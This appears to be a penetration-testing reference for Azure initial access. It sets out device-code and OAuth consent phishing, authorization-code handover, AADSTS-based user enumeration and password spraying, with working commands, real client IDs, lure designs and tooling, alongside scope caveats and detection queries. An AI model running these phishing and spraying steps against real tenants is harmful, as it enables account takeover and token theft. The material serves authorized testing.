
# Cloud Azure Initial Access — Phishing & Password Spraying

Scope/ROE and severity caveats: see `cloud-azure-methodology`. File-specific:
device-code and OAuth consent-grant phishing require interacting with a
real/simulated user and must be explicitly authorized as social engineering.
Password spraying is loud and lockout-risking — flag even in scope.

## Phishing-Based Initial Access

> [!CAUTION]
> The phishing techniques below involve a real (or simulated, if the engagement
> allows) end user interacting with a lure. Confirm phishing is
> explicitly in scope and authorized before running one — this is a
> different risk/authorization tier than enumeration and privesc.

### Device Code Authentication Phishing

Abuses the OAuth 2.0 **Device Authorization Grant**. The victim signs in
on the **real** `https://microsoft.com/devicelogin` page and completes
real MFA — this is not a fake portal and not an MFA bypass; the attacker
holds the matching `device_code` for the `user_code` the victim
types in, so the attacker's polling client receives the resulting access/
refresh/ID tokens instead of (or as well as) the victim's own client.
Effective specifically against Microsoft first-party public clients: no
client secret to forge, and the protocol doesn't cryptographically bind
the code-display device to the browser completing sign-in.

```bash
# 1. Request a device code for a useful public client + resource
curl -X POST "https://login.microsoftonline.com/common/oauth2/v2.0/devicecode" \
  --data-urlencode "client_id=d3590ed6-52b3-4102-aeff-aad2292ab01c" \
  --data-urlencode "scope=https://graph.microsoft.com/.default offline_access"
# -> send victim the returned user_code + verification_uri

# 2. Poll until the victim completes sign-in
curl -X POST "https://login.microsoftonline.com/common/oauth2/v2.0/token" \
  --data-urlencode "grant_type=urn:ietf:params:oauth:grant-type:device_code" \
  --data-urlencode "client_id=d3590ed6-52b3-4102-aeff-aad2292ab01c" \
  --data-urlencode "device_code=<DEVICE_CODE>"
```

High-value first-party client IDs: `d3590ed6-52b3-4102-aeff-aad2292ab01c`
(Microsoft Office), `04b07795-8ddb-461a-bbee-02f9e1bf7b46` (Azure CLI),
`1950a258-227b-4e31-a9cf-717495945fc2` (Azure PowerShell).

Requesting `offline_access` returns a refresh token surviving the ~1h
access-token lifetime; combined with FOCI (`references/entraid-enumeration-tokens.md` § FOCI — cross-client, cross-tenant refresh token privesc), that refresh token
pivots to other Microsoft resources/clients without another MFA prompt.
**A password reset alone does not invalidate an already-issued refresh
token** — session revocation is a separate response action.

```powershell
Import-Module .\TokenTactics.psd1
Get-AzureToken -Client MSGraph
```
```bash
roadtx gettokens --device-code -c msgraph -r msgraph
```

Against the Authentication Broker client the grant becomes a registered
device and a PRT that outlive a password reset
(`references/endpoint-tokens-prt.md`). The lure need not show a code as
one: a fake meeting-booking page labels it a "Booking Reference", its copy
button copies it and a popup opens the real `devicelogin`.

Detection signal: `SigninLogs | where AuthenticationProtocol =~ "deviceCode"`
— baseline how rare this is per tenant, then watch for high-value client
IDs, an IP/geo split between victim sign-in and later token use, and
`New-InboxRule`/`Set-InboxRule` immediately after.

### The victim hands over the authorization code (ConsentFix)

**Assumption:** taking a session needs a cloned or relayed sign-in page, so phishing-resistant
MFA stops it.
**Signal:** social engineering is approved and users can sign in to the Azure CLI or another
pre-consented first-party public client.
**Where:** such a client's `localhost` redirect. After a real sign-in (silent if already signed in) the
browser lands on a `http://localhost...?code=` page that fails to load, and the user is talked into
pasting or dragging that URL back.
**Test:** with a test user, open the first URL, then redeem the code from another host within a minute
(`AADSTS70008` means it expired; have the second command ready). `redirect_uri` is identical in both:

```bash
# https://login.microsoftonline.com/organizations/oauth2/v2.0/authorize?client_id=04b07795-8ddb-461a-bbee-02f9e1bf7b46&response_type=code&redirect_uri=http%3A%2F%2Flocalhost%3A1605%2F&scope=https%3A%2F%2Fgraph.microsoft.com%2F.default%20offline_access
curl -s -X POST "https://login.microsoftonline.com/organizations/oauth2/v2.0/token" \
  -d "client_id=04b07795-8ddb-461a-bbee-02f9e1bf7b46" -d "grant_type=authorization_code" \
  -d "scope=https://graph.microsoft.com/.default offline_access" \
  -d "redirect_uri=http://localhost:1605/" --data-urlencode "code=<code>"
```

PKCE is not required of this client, and would not help: whoever built the first URL holds the verifier.
**Proof:** tokens for the user on a host where no password or MFA was entered.
**Not it:** a developer's own `az login`, redeemed from the address that signed in.
**Siblings:** with the Authentication Broker client the result leads to a PRT.

A lure URL on a Microsoft domain also exists: a link for an attacker tenant federated to the attacker's
AD FS sends the browser on to `/adfs/ls/` on their host.

### OAuth Consent-Grant Phishing

Apps request permissions that execute **on behalf of the consenting
user** — an app asking for admin-level permissions still can't act
administratively if the consenting user isn't an admin. Two shapes:

- **Unauthenticated / external**: register an app in an attacker-owned
  tenant with low-risk scopes (`User.Read`, `User.ReadBasic.All`), phish
  a user in the target tenant into consenting. Requires the target tenant
  to allow consent to apps from external tenants. If the phished user
  happens to be able to consent to *any* permission set, the app can
  request privileged scopes too.
- **Authenticated / internal**: from a compromised principal, register
  the app **inside** the target tenant and phish a privileged user who
  *can* grant admin-consent-gated permissions — the goal is scopes that
  require an admin to approve.

Check who can consent, and to what:
```bash
az rest --method GET --url "https://graph.microsoft.com/v1.0/policies/authorizationPolicy"
# permissionGrantPoliciesAssigned:
#   ManagePermissionGrantsForSelf.microsoft-user-default-legacy         -> users can consent to ANY app
#   ManagePermissionGrantsForOwnedResource.microsoft-dynamically-managed-permissions-for-team -> verified-publisher/org apps, selected perms only
#   (neither present, only the -for-chat/-for-team owned-resource entries) -> user consent disabled entirely
az rest --method GET --url "https://graph.microsoft.com/v1.0/policies/permissionGrantPolicies"   # policy definitions
```
If user consent is disabled, target **Global Administrator**,
**Application Administrator**, or **Cloud Application Administrator**
instead (role template IDs: `references/entraid-enumeration.md` § Service Principals & Applications) — they
can consent on behalf of the org.

Attack flow: register a domain resembling a trusted one, host a
callback-catching app on a subdomain, register a **multi-tenant**
application in the attacker's own tenant named after the target
organization with its redirect URI pointed at that subdomain, request
scopes like `Mail.Read`, `Files.ReadWrite.All`, `User.ReadBasic.All`, and
send victims a consent link containing the app's client ID:
```bash
# https://github.com/carlospolop/azure_oauth_phishing_example (not in the image: operator-provisioned; absent: hand back)
python3 azure_oauth_phishing_example.py --client-secret <secret> --client-id <id> \
  --scopes "email,Files.ReadWrite.All,Mail.Read,Notes.Read.All,offline_access,openid,profile,User.Read"
```
Non-Graph scopes work too — e.g. `https://management.azure.com/user_impersonation`
grants delegated access to Azure Resource Manager itself. Post-consent,
use the token directly:
```bash
curl -H "Authorization: Bearer $ACCESS_TOKEN" "https://graph.microsoft.com/v1.0/me/drive/root/children"
curl -H "Authorization: Bearer $ACCESS_TOKEN" "https://graph.microsoft.com/v1.0/me/messages"
```
Tooling: [`365-Stealer`](https://github.com/AlteredSecurity/365-Stealer),
[`O365-Attack-Toolkit`](https://github.com/mdsecactivebreach/o365-attack-toolkit).

**Applications-admin post-exploitation variant**: an Entra ID principal
that can manage an existing, already-trusted application can **add a new
redirect URI** (leaving the legitimate one intact) and send users a link
using it — auth completes silently if the user is already signed in, no
new consent prompt, no code control needed over the app itself. Widening
requested permissions instead does force a re-consent prompt.

## Pre-credential tenant and user enumeration

These queries go to the shared Microsoft identity endpoints (`login.microsoftonline.com`), not to a host the tenant owns. Run them only when the engagement scope names the tenant's Microsoft identity surface (its sign-in/federation endpoints and the domains being tested) or the operator approves that surface; the tenant domain or user names probed must belong to the scope.

**Tenant and federation discovery.** The harness asked Microsoft already: the fact `tenant:microsoft` of the domain, on the map, holds the tenant's `id`, its `cloud` and `region` and whether `sign-in` is `managed` (Entra ID's own) or `federated` (handed to the server `federation` names, an entry of the inventory whose sign-in page and certificates come next where the scope holds it), or `none` where the domain has no tenant. Where a DKIM record gives the tenant's own `name`, it lists the SharePoint and mail names of the tenant that resolve. Use the `id` for scope matching and for app and consent requests. A domain without the fact was not asked or not answered for, which says nothing of a tenant: name it in the hand-back and ask Microsoft nothing for it.

**User enumeration through sign-in error codes.** Password-grant and sign-in attempts return different `AADSTS` codes for an unknown user, a wrong password, a locked or disabled account, and an MFA or device challenge. The distinction is a valid-user oracle; each attempt is a failed sign-in and some codes also advance lockout counters, so pace and budget the guesses like a spray and state the noise.

```bash
curl -s -X POST "https://login.microsoftonline.com/common/oauth2/token" \
  --data-urlencode "grant_type=password" --data-urlencode "username=alice@target.tld" \
  --data-urlencode "password=<one-throwaway-value>" \
  --data-urlencode "client_id=1b730954-1685-4b74-9bfd-dac224a7b894" \
  --data-urlencode "resource=https://graph.microsoft.com/" | jq -r .error_description
```

| Code | Meaning for the account |
|---|---|
| `AADSTS50034` | User does not exist in the tenant |
| `AADSTS50126` | Wrong password (the user exists) |
| `AADSTS50053` | Account locked (exists, and the oracle has now locked it) |
| `AADSTS50057` | User account disabled (exists) |
| `AADSTS50079` | MFA required (password was accepted; the user exists) |
| `AADSTS50097` | Device authentication required (exists) |
| `AADSTS50158` | External security challenge required (exists) |
| `AADSTS700016` | Unknown application: with a made-up client ID, the password was accepted |

Read the description text for the code; newer tenants may return a generic message that hides the difference (`AADSTS50126` can be returned for unknown users too), so confirm the code table against the tenant's live responses before treating a list as validated. Valid-user confirmation is `AADSTS50126` or `AADSTS50079` (and the challenge codes); the sign-in request returns the error under `error_description` on the v1 token endpoint.

### A client ID that names no application

**Assumption:** a password test is recorded against an application and meets its policy.
**Test:** send the password grant above with a random UUID as `client_id`. `50034` is an unknown user,
`50126` a wrong password, `700016` a correct one: no token is issued, the sign-in log shows the ID with
a blank application name, and app-scoped Conditional Access and rate limits do not apply. Attempts
still count towards lockout.
**Proof:** on a test account, a good and a bad password answering differently, and the two log rows.
**Not it:** a tenant that answers both the same: the oracle is closed there.

## Password Spraying

Works against multiple Entra ID-adjacent endpoints (MS Graph,
Office 365 Reporting, Exchange OWA/EWS). **Very noisy and easily detected**;
forced password complexity and MFA can neutralize it — confirm the
detection risk is worth it, and always spray one password across many
users, never the reverse, to avoid lockouts. Smart lockout defaults to 10
failures then 60 seconds (3 in US Government clouds), counts familiar and
unfamiliar locations apart, ignores a repeat of the last three wrong
passwords (not under pass-through authentication) and answers
`AADSTS50053`; a tenant can set it tighter, so stay well under.

```powershell
. .\MSOLSpray\MSOLSpray.ps1
Invoke-MSOLSpray -UserList .\validemails.txt -Password 'Winter2025!' -Verbose
```
```bash
# not in the image: operator-provisioned (absent: hand back)
python3 o365spray.py --spray -U validemails.txt -p 'Winter2025!' --domain victim.com
```
```powershell
Invoke-PasswordSprayOWA -ExchHostname mail.domain.com -UserList .\userlist.txt -Password Spring2025 -Threads 15 -OutFile owa-creds.txt
Invoke-PasswordSprayEWS -ExchHostname mail.domain.com -UserList .\userlist.txt -Password Spring2025 -Threads 15 -OutFile ews-creds.txt
```
A raw ROPC POST (`references/entraid-enumeration-tokens.md`) validates a
single credential too.

## Next steps

- Sibling surfaces → `references/ca-device-bypass.md`, `references/entraid-enumeration-tokens.md`
- Broader cross-service chaining: see `references/entraid-persistence-pim.md`'s Next steps.
